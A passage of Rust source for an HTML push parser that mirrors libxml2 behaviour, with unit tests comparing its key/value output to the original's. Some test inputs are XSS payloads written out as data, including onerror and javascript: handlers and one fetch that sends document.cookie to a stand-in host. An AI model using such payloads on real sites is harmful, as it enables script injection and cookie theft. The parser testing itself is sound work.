        let priority = end_priority(newtag);
        for open in self.names.iter().rev() {
            if open == newtag {
                break;
            }
            if end_priority(open) > priority {
                return;
            }
        }
        if !self.names.iter().any(|open| open == newtag) {
            return;
        }
        while !self.name_is(newtag) {
            // closing an inline element this way is an error
            if self.name().is_some_and(|open| INLINE_FORMATTING.iter().any(|inline| inline.as_bytes() == open)) {
                self.err();
            }
            self.end_element(handlers, receiver);
        }
    }

    /// Opens the `html`, `head` or `body` that the start tag `newtag` implies.
    fn check_implied(&mut self, newtag: &[u8], handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        if newtag == b"html" {
            return;
        }
        if self.names.is_empty() {
            self.name_push(b"html");
            handlers.on_start_element(b"html", &Vec::new(), receiver);
        }
        if newtag == b"body" || newtag == b"head" {
            return;
        }
        if self.names.len() <= 1 && matches!(newtag, b"script" | b"style" | b"meta" | b"link" | b"title" | b"base") {
            if self.seen_head {
                return;
            }
            self.name_push(b"head");
            handlers.on_start_element(b"head", &Vec::new(), receiver);
        } else if !matches!(newtag, b"noframes" | b"frame" | b"frameset") {
            if self.seen_body || self.names.iter().any(|open| open == b"body" || open == b"head") {
                return;
            }
            self.name_push(b"body");
            handlers.on_start_element(b"body", &Vec::new(), receiver);
        }
    }

    /// Text that is in no element, or directly in `html` or `head`, gets a `p`
    /// around it.
    fn check_paragraph(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        if self.name().is_none_or(|open| open == b"html" || open == b"head") {
            self.auto_close(b"p", handlers, receiver);
            self.check_implied(b"p", handlers, receiver);
            self.name_push(b"p");
            handlers.on_start_element(b"p", &Vec::new(), receiver);
        }
    }

    /// Reads a start tag up to, but not including, its `>` or `/>`, and opens
    /// the element. `None` if there is no tag name; otherwise whether the tag
    /// was dropped because it is a misplaced `html`, `head` or `body`.
    fn parse_start_tag(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) -> Option<bool> {
        self.cur += 1;
        let Some(name) = self.parse_html_name() else {
            self.err();
            while self.raw() != 0 && self.raw() != b'>' {
                self.next_char();
            }
            return None;
        };
        self.auto_close(&name, handlers, receiver);
        self.check_implied(&name, handlers, receiver);
        let mut discard = false;
        if (!self.names.is_empty() && name == b"html") || (self.names.len() != 1 && name == b"head") {
            self.err();
            discard = true;
            self.depth += 1;
        }
        if name == b"body" {
            let open_bodies = self.names.iter().filter(|open| *open == b"body").count();
            if open_bodies > 0 {
                self.err();
                discard = true;
                self.depth += open_bodies;
            }
        }
        self.skip_blanks();
        let mut attributes: Attributes = Vec::new();
        while self.raw() != 0 && self.raw() != b'>' && !(self.raw() == b'/' && self.nxt(1) == b'>') {
            match self.parse_attribute() {
                Some((name, value)) => {
                    if attributes.iter().any(|(known, _)| *known == name) {
                        // the second one is dropped
                        self.err();
                    } else {
                        attributes.push((name, value));
                    }
                }
                None => {
                    // skip what cannot be an attribute
                    while self.raw() != 0 && !is_blank(self.raw()) && self.raw() != b'>' && !(self.raw() == b'/' && self.nxt(1) == b'>') {
                        self.next_char();
                    }
                }
            }
            self.skip_blanks();
        }
        if name == b"meta" && !attributes.is_empty() {
            self.check_meta(&attributes);
        }
        if !discard {
            self.name_push(&name);
            handlers.on_start_element(&name, &attributes, receiver);
        }
        Some(discard)
    }

    /// An end tag closes the innermost open element of that name, and with it
    /// the elements inside. One that matches nothing is an error.
    fn parse_end_tag(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        self.cur += 2;
        let Some(name) = self.parse_html_name() else { return };
        self.skip_blanks();
        if self.raw() != b'>' {
            self.err();
            while self.raw() != 0 && self.raw() != b'>' {
                self.next_char();
            }
        }
        if self.raw() == b'>' {
            self.cur += 1;
        }
        if self.depth > 0 && matches!(name.as_slice(), b"html" | b"body" | b"head") {
            // belongs to a start tag that was dropped
            self.depth -= 1;
            return;
        }
        if !self.names.contains(&name) {
            self.err();
            return;
        }
        self.auto_close_on_close(&name, handlers, receiver);
        if self.name_is(&name) {
            self.end_element(handlers, receiver);
        } else if self.name().is_some() {
            self.err();
        }
    }

    /// `&...;` in text. A reference that is not known stays as it is written.
    fn parse_reference(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        let mut out = Vec::new();
        if self.nxt(1) == b'#' {
            let c = self.parse_char_ref();
            if c == 0 {
                return;
            }
            push_utf8(&mut out, c);
            self.check_paragraph(handlers, receiver);
            handlers.on_characters(&out);
            return;
        }
        let (entity, name) = self.parse_entity_ref();
        self.check_paragraph(handlers, receiver);
        match (entity, name) {
            (_, None) => handlers.on_characters(b"&"),
            (Some(value), _) if value > 0 => {
                push_utf8(&mut out, value);
                handlers.on_characters(&out);
            }
            (_, Some(name)) => {
                handlers.on_characters(b"&");
                handlers.on_characters(&name);
            }
        }
    }

    /// Hands a piece of text to the handlers. Blanks before a tag, where no
    /// text is expected, do not start a paragraph.
    fn flush_text(&mut self, text: &[u8], handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        let ignorable = text.iter().all(|&c| is_blank(c))
            && (self.cur >= self.input.len() || self.raw() == 0 || (self.raw() == b'<' && self.name().is_none_or(|open| open == b"html" || open == b"head")));
        if !ignorable {
            self.check_paragraph(handlers, receiver);
        }
        handlers.on_characters(text);
    }

    /// Text up to the next `<`, `&` or the end of what arrived.
    fn parse_char_data(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        let mut buf = Vec::new();
        let (mut c, mut len) = self.current_char();
        while c != u32::from(b'<') && c != u32::from(b'&') && c != 0 {
            if !is_char(c) {
                self.err();
            } else if len == 1 {
                buf.push(c as u8);
            } else {
                buf.extend_from_slice(&self.input[self.cur..self.cur + len]);
            }
            // libxml2 looks at the byte it stands on to tell blanks apart
            if buf.len() >= BIG_BUFFER_SIZE {
                self.flush_text(&buf, handlers, receiver);
                buf.clear();
            }
            self.cur += len;
            (c, len) = self.current_char();
        }
        if !buf.is_empty() {
            self.flush_text(&buf, handlers, receiver);
        } else if c == 0 {
            // the input ended with nothing left to hand on: the parse is over
            self.instate = InState::Eof;
        }
    }

    /// The content of `script` and `style`: plain text up to the end tag of
    /// the element. Another end tag in it is an error and part of the text.
    fn parse_script(&mut self, handlers: &mut Handlers) {
        let mut buf = Vec::new();
        let (mut c, mut len) = self.current_char();
        while c != 0 {
            if c == u32::from(b'<') && self.nxt(1) == b'/' {
                let name = self.name().unwrap_or_default();
                let tag = &self.input[(self.cur + 2).min(self.input.len())..];
                if tag.len() >= name.len() && tag[..name.len()].eq_ignore_ascii_case(name) {
                    break;
                }
                self.err();
            }
            if !is_char(c) {
                self.err();
            } else if len == 1 {
                buf.push(c as u8);
            } else {
                buf.extend_from_slice(&self.input[self.cur..self.cur + len]);
            }
            if buf.len() >= BIG_BUFFER_SIZE {
                handlers.on_characters(&buf);
                buf.clear();
            }
            self.cur += len;
            (c, len) = self.current_char();
        }
        if !buf.is_empty() {
            handlers.on_characters(&buf);
        }
    }

    /// `<!-- ... -->`, also closed by `--!>`.
    fn parse_comment(&mut self) {
        self.cur += 4;
        let (mut q, len) = self.current_char();
        if q == 0 {
            return self.err();
        }
        self.cur += len;
        let (mut r, len) = self.current_char();
        if r == 0 {
            return self.err();
        }
        self.cur += len;
        let (mut c, mut len) = self.current_char();
        let dash = u32::from(b'-');
        while c != 0 && (c != u32::from(b'>') || r != dash || q != dash) {
            self.cur += len;
            let (next, next_len) = self.current_char();
            if q == dash && r == dash && c == u32::from(b'!') && next == u32::from(b'>') {
                self.err();
                c = u32::from(b'>');
                break;
            }
            if !is_char(q) {
                self.err();
            }
            (q, r, c, len) = (r, c, next, next_len);
        }
        if c == u32::from(b'>') {
            self.next();
        } else {
            self.err();
        }
    }

    /// `<?target ...>`.
    fn parse_pi(&mut self) {
        self.cur += 2;
        if self.parse_name().is_none() {
            return self.err();
        }
        if self.raw() == b'>' {
            self.cur += 1;
            return;
        }
        if !is_blank(self.raw()) {
            self.err();
        }
        self.skip_blanks();
        let (mut c, mut len) = self.current_char();
        while c != 0 && c != u32::from(b'>') {
            if !is_char(c) {
                self.err();
            }
            self.cur += len;
            (c, len) = self.current_char();
        }
        if c == u32::from(b'>') {
            self.cur += 1;
        } else {
            self.err();
        }
    }

    /// A quoted literal of a document type declaration. False if it is missing,
    /// not closed, or holds a byte it may not.
    fn parse_literal(&mut self, public: bool) -> bool {
        let quote = self.raw();
        if quote != b'"' && quote != b'\'' {
            self.err();
            return false;
        }
        self.cur += 1;
        let mut valid = true;
        while self.raw() != 0 && self.raw() != quote {
            let c = self.raw();
            if (public && !is_pubid_char(c)) || (!public && !is_char(u32::from(c))) {
                self.err();
                valid = false;
            }
            self.next_char();
        }
        if self.raw() != quote {
            self.err();
            return false;
        }
        self.cur += 1;
        valid
    }

    /// `<!DOCTYPE name ...>`. Nothing in it is reported.
    fn parse_doctype_decl(&mut self) {
        self.cur += 9;
        self.skip_blanks();
        if self.parse_name().is_none() {
            self.err();
        }
        self.skip_blanks();
        let keyword = self.rest().get(..6).map(<[u8]>::to_ascii_uppercase).unwrap_or_default();
        if keyword == b"SYSTEM" || keyword == b"PUBLIC" {
            self.cur += 6;
            if !is_blank(self.raw()) {
                self.err();
            }
            self.skip_blanks();
            if keyword == b"SYSTEM" {
                if !self.parse_literal(false) {
                    self.err();
                }
            } else {
                if !self.parse_literal(true) {
                    self.err();
                }
                self.skip_blanks();
                if self.raw() == b'"' || self.raw() == b'\'' {
                    self.parse_literal(false);
                }
            }
        }
        self.skip_blanks();
        if self.raw() != b'>' {
            self.err();
            while self.raw() != 0 && self.raw() != b'>' {
                self.next_char();
            }
        }
        if self.raw() == b'>' {
            self.cur += 1;
        }
    }

    /// Looks for `first` (followed by `next`, if that is not zero) in what
    /// arrived, from where the last search gave up. With `ignore_attr_values`,
    /// quoted stretches are skipped. A search that gave up inside a quoted
    /// stretch no longer knows which quote opened it and never finds its end:
    /// that is libxml2's behaviour, and it means such a tag is only read once
    /// the input is over.
    fn lookup(&mut self, first: u8, next: u8, ignore_attr_values: bool) -> Option<usize> {
        let mut base = self.cur;
        let mut in_value = false;
        let mut delimiter = 0;
        if self.check_index > base {
            base = self.check_index;
            in_value = self.in_value;
        }
        let len = self.input.len().saturating_sub(usize::from(next != 0));
        while base < len {
            let c = self.input[base];
            base += 1;
            if ignore_attr_values {
                if c == b'"' || c == b'\'' {
                    if !in_value {
                        delimiter = c;
                        in_value = true;
                        continue;
                    }
                    if c == delimiter {
                        in_value = false;
                        continue;
                    }
                } else if in_value {
                    continue;
                }
            }
            if c == first && (next == 0 || self.input[base] == next) {
                self.check_index = 0;
                return Some(base - 1 - self.cur);
            }
        }
        self.check_index = base;
        self.in_value = in_value;
        None
    }

    /// Whether the end of a comment has arrived: `-->` or `--!>`.
    fn comment_end_available(&mut self) -> bool {
        while let Some(mark) = self.lookup(b'-', b'-', false) {
            if self.nxt(mark + 2) == b'>' || (self.nxt(mark + 2) == b'!' && self.nxt(mark + 3) == b'>') {
                return true;
            }
            self.check_index = self.cur + mark + 1;
        }
        false
    }

    /// Reads as much of the input as is complete; all of it once `terminate` is set.
    fn try_or_finish(&mut self, terminate: bool, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        loop {
            let avail = self.avail();
            if avail == 0 && terminate {
                self.auto_close_on_end(handlers, receiver);
                self.instate = InState::Eof;
            }
            if avail < 1 {
                return;
            }
            if self.raw() == 0 {
                // zero bytes between two things are skipped
                self.cur += 1;
                continue;
            }
            let (c, next) = (self.raw(), self.nxt(1));
            match self.instate {
                InState::Eof => return,
                InState::Start => {
                    self.skip_blanks();
                    if self.starts_with_doctype() {
                        if !terminate && self.lookup(b'>', 0, true).is_none() {
                            return;
                        }
                        self.parse_doctype_decl();
                        self.instate = InState::Prolog;
                    } else {
                        self.instate = InState::Misc;
                    }
                }
                InState::Misc | InState::Prolog => {
                    let misc = self.instate == InState::Misc;
                    self.skip_blanks();
                    let avail = self.avail();
                    if avail < 1 || (avail < 2 && !(misc && terminate)) {
                        return;
                    }
                    if self.starts_with(b"<!--") {
                        if !terminate && !self.comment_end_available() {
                            return;
                        }
                        self.parse_comment();
                    } else if self.starts_with(b"<?") {
                        if !terminate && self.lookup(b'>', 0, false).is_none() {
                            return;
                        }
                        self.parse_pi();
                    } else if misc && self.starts_with_doctype() {
                        if !terminate && self.lookup(b'>', 0, true).is_none() {
                            return;
                        }
                        self.parse_doctype_decl();
                        self.instate = InState::Prolog;
                    } else if self.starts_with(b"<!") && avail < if misc { 9 } else { 4 } {
                        return;
                    } else {
                        self.instate = InState::Content;
                    }
                }
                InState::Epilog => {
                    if is_blank(c) {
                        self.parse_char_data(handlers, receiver);
                        return;
                    }
                    if avail < 2 {
                        return;
                    }
                    if self.starts_with(b"<!--") {
                        if !terminate && !self.comment_end_available() {
                            return;
                        }
                        self.parse_comment();
                    } else if self.starts_with(b"<?") {
                        if !terminate && self.lookup(b'>', 0, false).is_none() {
                            return;
                        }
                        self.parse_pi();
                    } else if self.starts_with(b"<!") && avail < 4 {
                        return;
                    } else {
                        // Something after the last element. libxml2 notes
                        // failure without raising an error, so the original
                        // only gives up if an error was raised before.
                        self.errno = true;
                        self.instate = InState::Eof;
                        return;
                    }
                }
                InState::StartTag => {
                    if avail < 2 && !terminate {
                        return;
                    }
                    if c != b'<' {
                        self.instate = InState::Content;
                        continue;
                    }
                    if avail >= 2 && next == b'/' {
                        self.instate = InState::EndTag;
                        self.check_index = 0;
                        continue;
                    }
                    if !terminate && self.lookup(b'>', 0, true).is_none() {
                        return;
                    }
                    let discarded = self.parse_start_tag(handlers, receiver);
                    let (Some(_), Some(name)) = (discarded, self.name().map(<[u8]>::to_vec)) else {
                        if self.raw() == b'>' {
                            self.cur += 1;
                        }
                        continue;
                    };
                    let known = is_known_element(&name);
                    if !known {
                        self.err();
                    }
                    if self.starts_with(b"/>") {
                        self.cur += 2;
                        self.end_element(handlers, receiver);
                    } else if self.raw() == b'>' {
                        self.cur += 1;
                        if known && is_empty_element(&name) {
                            self.end_element(handlers, receiver);
                        }
                    } else {
                        // The tag has no end. libxml2 forgets the element
                        // without telling the handlers, which keep it open.
                        self.err();
                        self.names.pop();
                    }
                    self.instate = InState::Content;
                }
                InState::Content => {
                    if avail == 1 && terminate && c != b'<' && c != b'&' {
                        if !is_blank(c) {
                            self.check_paragraph(handlers, receiver);
                        }
                        handlers.on_characters(&[c]);
                        self.check_index = 0;
                        self.cur += 1;
                        continue;
                    }
                    if avail < 2 {
                        return;
                    }
                    if self.name_is(b"script") || self.name_is(b"style") {
                        if !terminate {
                            // the end tag has to be there, and something after its `</`
                            match self.lookup(b'<', b'/', false) {
                                Some(index) if self.nxt(index + 2) != 0 => {}
                                _ => return,
                            }
                        }
                        self.parse_script(handlers);
                        if c == b'<' && next == b'/' {
                            self.instate = InState::EndTag;
                            self.check_index = 0;
                        }
                    } else if self.starts_with_doctype() {
                        if !terminate && self.lookup(b'>', 0, true).is_none() {
                            return;
                        }
                        // only allowed at the start of the document
                        self.err();
                        self.parse_doctype_decl();
                    } else if self.starts_with(b"<!--") {
                        if !terminate && !self.comment_end_available() {
                            return;
                        }
                        self.parse_comment();
                    } else if c == b'<' && next == b'?' {
                        if !terminate && self.lookup(b'>', 0, false).is_none() {
                            return;
                        }
                        self.parse_pi();
                    } else if c == b'<' && next == b'!' && avail < 4 {
                        return;
                    } else if c == b'<' && next == b'/' {
                        self.instate = InState::EndTag;
                        self.check_index = 0;
                    } else if c == b'<' && next.is_ascii_alphabetic() {
                        self.instate = InState::StartTag;
                        self.check_index = 0;
                    } else if c == b'<' {
                        // a `<` that starts no tag is text
                        handlers.on_characters(b"<");
                        self.cur += 1;
                    } else {
                        // text waits for the tag that ends it
                        if !terminate && self.lookup(b'<', 0, false).is_none() {
                            return;
                        }
                        self.check_index = 0;
                        while self.instate != InState::Eof && self.raw() != b'<' && self.cur < self.input.len() {
                            if self.raw() == b'&' {
                                self.parse_reference(handlers, receiver);
                            } else {
                                self.parse_char_data(handlers, receiver);
                            }
                        }
                    }
                }
                InState::EndTag => {
                    if avail < 2 || (!terminate && self.lookup(b'>', 0, false).is_none()) {
                        return;
                    }
                    self.parse_end_tag(handlers, receiver);
                    self.instate = if self.names.is_empty() { InState::Epilog } else { InState::Content };
                    self.check_index = 0;
                }
            }
        }
    }

    /// Takes the next piece of the document. True once libxml2 would report failure.
    fn parse_chunk(&mut self, chunk: &[u8], terminate: bool, handlers: &mut Handlers, receiver: &mut dyn Receiver) -> bool {
        if self.instate != InState::Eof {
            self.append(chunk);
        }
        self.try_or_finish(terminate, handlers, receiver);
        let read = self.cur.min(self.input.len());
        self.input.drain(..read);
        self.check_index = self.check_index.saturating_sub(read);
        self.cur = 0;
        if terminate {
            if !matches!(self.instate, InState::Eof | InState::Epilog | InState::Misc) {
                // input was left over; again without an error being raised
                self.errno = true;
            }
            self.instate = InState::Eof;
        }
        self.errno
    }
}

/// Inline elements whose end tag may not be left out.
const INLINE_FORMATTING: &[&str] = &["b", "big", "center", "em", "font", "i", "s", "small", "strike", "strong", "sub", "sup", "tt", "u"];

#[derive(PartialEq)]
enum State {
    Start,
    AccumulateFirstBytes,
    StartParsing,
    Parsing,
    Error,
}

/// The HTML parser.
pub struct ParserHtml {
    state: State,
    /// The first bytes, kept until there are enough to start on.
    buf: Vec<u8>,
    sax: Option<Sax>,
    handlers: Handlers,
}

impl ParserHtml {
    pub fn new(parser_depth: usize) -> Self {
        let mut key = KeyStack::new();
        // the only part of the key that is ever reported
        key.push(b"html");
        Self {
            state: State::Start,
            buf: Vec::new(),
            sax: None,
            handlers: Handlers {
                receiver: Buffered::new(parser_depth),
                key,
                // takes the text that is in no element; never reported
                elem_track_stack: vec![ElemTrackInfo::default()],
                failed: false,
                parser_depth,
            },
        }
    }
}

impl Parser for ParserHtml {
    /// An empty `data` means the end of the input, as for `finish`.
    ///
    /// The parse only starts with the byte that follows the first four (five,
    /// if one of them is a question mark), so a document of exactly that length
    /// is never read, as in the original.
    fn push(&mut self, data: &[u8], receiver: &mut dyn Receiver) -> usize {
        if data.is_empty() {
            if let Some(sax) = &mut self.sax {
                let rejected = sax.parse_chunk(&[], true, &mut self.handlers, receiver) && sax.last_error;
                if rejected || self.handlers.failed {
                    self.state = State::Error;
                }
                if rejected {
                    return usize::MAX;
                }
            }
            return self.buf.len();
        }
        let mut expected_buffer_len = FIRST_BUFFER_SIZE - 1;
        let mut i = 0;
        while i < data.len() {
            match self.state {
                State::Start | State::AccumulateFirstBytes => {
                    self.state = State::AccumulateFirstBytes;
                    self.buf.push(data[i]);
                    if data[i] == b'?' {
                        expected_buffer_len = FIRST_BUFFER_SIZE;
                    }
                    // The original compares for equality and overruns its
                    // buffer when the count is stepped over between two calls.
                    if self.buf.len() >= expected_buffer_len {
                        self.state = State::StartParsing;
                    }
                }
                State::StartParsing | State::Parsing => {
                    self.state = State::Parsing;
                    let sax = self.sax.get_or_insert_with(|| Sax::new(&self.buf));
                    if sax.parse_chunk(&data[i..], false, &mut self.handlers, receiver) && sax.last_error {
                        self.state = State::Error;
                        return 0;
                    }
                    if self.handlers.failed {
                        self.state = State::Error;
                    }
                    i = data.len() - 1;
                }
                State::Error => return 0,
            }
            i += 1;
        }
        i
    }

    fn finish(&mut self, receiver: &mut dyn Receiver) {
        self.push(&[], receiver);
    }

    fn name(&self) -> &'static str {
        "ParserHTML"
    }

    fn error(&self) -> bool {
        self.state == State::Error
    }

    fn depth(&self) -> usize {
        self.handlers.key.nesting()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // The expectations are what the original reports: ParserHTML.cc was built
    // against libxml2 2.9.13 with a receiver that writes down every pair, and
    // run on each of these documents.

    /// A document, the pairs it reports as `key=value`, and whether the parser
    /// gives up on it.
    type Case = (&'static [u8], &'static [&'static [u8]], bool);

    /// Writes down the pairs as `key=value`.
    #[derive(Default)]
    struct Seen(Vec<Vec<u8>>);

    impl Receiver for Seen {
        fn on_kv(&mut self, key: &[u8], value: &[u8], flags: u32, parser_depth: usize) -> i32 {
            // none of the values is long enough to arrive in pieces
            assert_eq!((flags, parser_depth), (F_BOTH, 3));
            self.0.push([key, b"=", value].concat());
            0
        }
    }

    fn parse(pieces: &[&[u8]]) -> (Vec<Vec<u8>>, bool) {
        let (mut parser, mut seen) = (ParserHtml::new(3), Seen::default());
        // an empty piece would stand for the end of the input
        for piece in pieces.iter().filter(|piece| !piece.is_empty()) {
            parser.push(piece, &mut seen);
        }
        parser.finish(&mut seen);
        (seen.0, parser.error())
    }

    fn pairs(expected: &[&[u8]]) -> Vec<Vec<u8>> {
        expected.iter().map(|pair| pair.to_vec()).collect()
    }

    fn check(cases: &[Case]) {
        for &(input, expected, error) in cases {
            assert_eq!(parse(&[input]), (pairs(expected), error), "{}", String::from_utf8_lossy(input));
        }
    }

    /// Whole, byte by byte, and in pieces of seven bytes: the same each time.
    fn check_in_pieces(cases: &[Case]) {
        check(cases);
        for &(input, expected, error) in cases {
            for size in [1, 7] {
                let pieces: Vec<&[u8]> = input.chunks(size).collect();
                assert_eq!(parse(&pieces), (pairs(expected), error), "{} in pieces of {size}", String::from_utf8_lossy(input));
            }
        }
    }

    /// A long text is handed on in pieces, the first of them marked as such.
    #[test]
    fn long_text() {
        use crate::parser::{Recorder, F_FIRST, F_LAST};
        let (mut parser, mut seen) = (ParserHtml::new(3), Recorder::default());
        let document = [b"<p>".as_slice(), &b"word ".repeat(8000), b"</p>"].concat();
        assert_eq!(parser.push(&document, &mut seen), document.len());
        parser.finish(&mut seen);
        let shape: Vec<(&str, usize, u32)> = seen.pairs.iter().map(|pair| (pair.0.as_str(), pair.1.len(), pair.2)).collect();
        // the text arrives in pieces of 1000 bytes, each of which loses the blank at its end
        assert_eq!(shape, [("html", 39960, F_FIRST), ("html", 0, F_LAST)]);
        assert!(!parser.error());
    }

    /// The one expectation that is not taken from a run of the original: the
    /// libxml2 at hand was 2.9.13, which drops a `<` that starts no tag along
    /// with the text up to the next `>` and reports an error. This is what
    /// the source of 2.9.14 does.
    #[test]
    fn less_than_that_starts_no_tag() {
        check_in_pieces(&[
            (b"<p>1 < 2 and 3 > 2</p>", &[b"html=1<2 and 3 > 2"], false),
            (b"<p>a <3 b</p>", &[b"html=a<3 b"], false),
            (b"<p>a <> b</p>", &[b"html=a<> b"], false),
        ]);
    }

    #[test]
    fn name_and_depth() {
        let (mut parser, mut seen) = (ParserHtml::new(3), Seen::default());
        assert_eq!(parser.name(), "ParserHTML");
        assert_eq!(parser.push(b"<div><p>", &mut seen), 8);
        // html, body, div and p
        assert_eq!(parser.depth(), 4);
        assert_eq!(parser.push(b"t</p>", &mut seen), 5);
        assert_eq!(parser.depth(), 3);
        // once it has failed, nothing more is taken
        assert_eq!(parser.push(b"</nosuch>", &mut seen), 0);
        assert!(parser.error());
        assert_eq!(parser.push(b"<p>", &mut seen), 0);
    }

    /// Every value is reported under the key html: the text of an element when it
    /// closes, with html, body and p added where the document leaves them out.
    #[test]
    fn elements_and_text() {
        check_in_pieces(&[
            (b"<html><body><p>text</p></body></html>", &[b"html=text"], false),
            (b"<p>text</p>", &[b"html=text"], false),
            (b"text only", &[b"html=text only"], false),
            (b"<div><span>a</span><span>b</span></div>", &[b"html=a", b"html=b"], false),
            (b"<div>sta<b>zzz</b>rt</div>", &[b"html=zzz", b"html=start"], false),
            (b"<p>  padded  </p>", &[b"html=padded"], false),
            (b"<p>\n line1\n line2\n</p>", &[b"html=line1\n line2"], false),
            (b"<p>a\r\nb</p>", &[b"html=a\r\nb"], false),
            (b"<p>caf\xc3\xa9 \xe2\x82\xac</p>", &[b"html=caf\xc3\xa9 \xe2\x82\xac"], false),
            (b"<DIV CLASS=\"Upper\">Text</DIV>", &[b"html=Upper", b"html=Text"], false),
            (b"<p>t</p><p>u</p>", &[b"html=t", b"html=u"], false),
            (b"<span>a</span> <span>b</span>", &[b"html=a", b"html=b"], false),
            (b"<body><p>a</p>text<p>b</p></body>", &[b"html=a", b"html=b", b"html=text"], false),
            (b"<p>select * from users where id=1 or 1=1--</p>", &[b"html=select * from users where id=1 or 1=1--"], false),
            (b"<pre>\n pre \n</pre>", &[b"html=pre"], false),
            (b"<!DOCTYPE html><html><body>t</body></html>", &[b"html=t"], false),
            (b"<!DOCTYPE html PUBLIC \"-//W3C//DTD HTML 4.01//EN\" \"http://www.w3.org/TR/html4/strict.dtd\"><html><body>t</body></html>", &[b"html=t"], false),
            (b"<html xmlns=\"http://www.w3.org/1999/xhtml\" lang=\"en\"><body>t</body></html>", &[b"html=http://www.w3.org/1999/xhtml", b"html=en", b"html=t"], false),
        ]);
    }

    /// Attribute values are reported when the start tag is read: quoted or not,
    /// with references resolved; an attribute without a value is reported as empty.
    #[test]
    fn attributes() {
        check_in_pieces(&[
            (b"<a href=\"http://x/\">link</a>", &[b"html=http://x/", b"html=link"], false),
            (b"<a href=http://x/ title=unquoted>link</a>", &[b"html=http://x/", b"html=unquoted", b"html=link"], false),
            (b"<input type=text value=\"v\" disabled>", &[b"html=text", b"html=v", b"html=", b"html="], false),
            (b"<img src=x onerror=alert(1)>", &[b"html=x", b"html=alert(1)", b"html="], false),
            (b"<img src=\"x\" onerror=\"alert(1)\">", &[b"html=x", b"html=alert(1)", b"html="], false),
            (b"<a href=\"?a=1&amp;b=2&c=3\">t</a>", &[b"html=?a=1&b=2&c=3", b"html=t"], true),
            (b"<a href=\"&#106;avascript:alert(1)\">t</a>", &[b"html=javascript:alert(1)", b"html=t"], false),
            (b"<a href='single \"dq\"'>t</a>", &[b"html=single \"dq\"", b"html=t"], false),
            (b"<div class>t</div>", &[b"html=", b"html=t"], false),
            (b"<div class=>t</div>", &[b"html=", b"html=t"], false),
            (b"<a   href = \"x\"   >t</a>", &[b"html=x", b"html=t"], false),
            (b"<a\nhref=\"x\"\n>t</a>", &[b"html=x", b"html=t"], false),
            (b"<a href=\"x\"title=\"y\">t</a>", &[b"html=x", b"html=y", b"html=t"], false),
            (b"<a href=\"  sp  aced  \">t</a>", &[b"html=  sp  aced  ", b"html=t"], false),
            (b"<a href=\"tab\tnl\n\">t</a>", &[b"html=tab\tnl\n", b"html=t"], false),
            (b"<a href=\"caf\xc3\xa9\">t</a>", &[b"html=caf\xc3\xa9", b"html=t"], false),
            (b"<A HREF=\"X\">T</A>", &[b"html=X", b"html=T"], false),
            (b"<a href=\"&quot;&lt;&gt;&amp;&apos;\">t</a>", &[b"html=\"<>&'", b"html=t"], false),
            (b"<a href=&quot;x&quot;>t</a>", &[b"html=\"x\"", b"html=t"], false),
            (b"<p title=\"a>b\">t</p>", &[b"html=a>b", b"html=t"], false),
            (b"<p title=\"a<b\">t</p>", &[b"html=a<b", b"html=t"], false),
            (b"<button onclick=\"a('b')\">ok</button>", &[b"html=a('b')", b"html=ok"], false),
            (b"<body onload=alert(1)>", &[b"html=alert(1)", b"html="], false),
            (b"<iframe src=\"javascript:alert(1)\"></iframe>", &[b"html=javascript:alert(1)", b"html="], false),
            (b"<a href=\"javascript:alert(document.cookie)\">x</a><img src=1 onerror=\"fetch('//x/'+document.cookie)\">", &[b"html=javascript:alert(document.cookie)", b"html=x", b"html=1", b"html=fetch('//x/'+document.cookie)", b"html="], false),
        ]);
    }

    /// Elements without an end tag close at once, and a start tag closes the open
    /// elements it cannot be inside.
    #[test]
    fn void_and_implied_elements() {
        check_in_pieces(&[
            (b"<br>", &[], false),
            (b"<br/>", &[b"html="], false),
            (b"<p>one<br>two</p>", &[b"html=", b"html=onetwo"], false),
            (b"<p>one<p>two", &[b"html=one", b"html=two"], false),
            (b"<ul><li>a<li>b</ul>", &[b"html=a", b"html=b"], false),
            (b"<table><tr><td>1<td>2<tr><td>3</table>", &[b"html=1", b"html=2", b"html=3"], false),
            (b"<dl><dt>t<dd>d<dt>t2<dd>d2</dl>", &[b"html=t", b"html=d", b"html=t2", b"html=d2"], false),
            (b"<p>a<hr>b", &[b"html=a", b"html=", b"html=b"], false),
            (b"<li>a</li><li>b</li>", &[b"html=a", b"html=b"], false),
            (b"<td>cell</td>", &[b"html=cell"], false),
            (b"<form action=\"/x\" method=post><input name=a value=1><textarea>ta</textarea><select><option>o1<option selected>o2</select></form>", &[b"html=/x", b"html=post", b"html=a", b"html=1", b"html=", b"html=ta", b"html=o1", b"html=", b"html=o2"], false),
            (b"<head><meta charset=\"utf-8\"><link rel=stylesheet href=x.css></head>", &[b"html=utf-8", b"html=", b"html=stylesheet", b"html=x.css", b"html="], false),
            (b"<object data=x><param name=a value=b></object>", &[b"html=x", b"html=a", b"html=b", b"html="], false),
            (b"<h1>h<h2>i</h2></h1>", &[b"html=i", b"html=h"], false),
            (b"<p x=1 y=2 z=3/>t", &[b"html=1", b"html=2", b"html=3/", b"html=t"], false),
        ]);
    }

    /// Elements without an end tag close at once, and a start tag closes the open
    /// elements it cannot be inside. These come out differently when cut into
    /// pieces.
    #[test]
    fn void_and_implied_elements_whole() {
        check(&[
            (b"<html><head><title>T</title><script>x</script></head><body onload=\"evil()\">b</body></html>", &[b"html=T", b"html=x", b"html=evil()", b"html=b"], false),
        ]);
    }

    /// The content of script and style is plain text up to their end tag.
    #[test]
    fn script_and_style() {
        check_in_pieces(&[
            (b"<script type=\"text/javascript\">var s = '<b>';</script>", &[b"html=text/javascript", b"html=var s = '<b>';"], false),
            (b"'><img src=x onerror=alert(1)>", &[b"html=x", b"html=alert(1)", b"html=", b"html='>"], false),
            (b"<script>unterminated", &[b"html=unterminated"], false),
            (b"<style>unterminated", &[b"html=unterminated"], false),
        ]);
    }

    /// The content of script and style is plain text up to their end tag. These
    /// come out differently when cut into pieces.
    #[test]
    fn script_and_style_whole() {
        check(&[
            (b"<script>alert(1)</script>", &[b"html=alert(1)"], false),
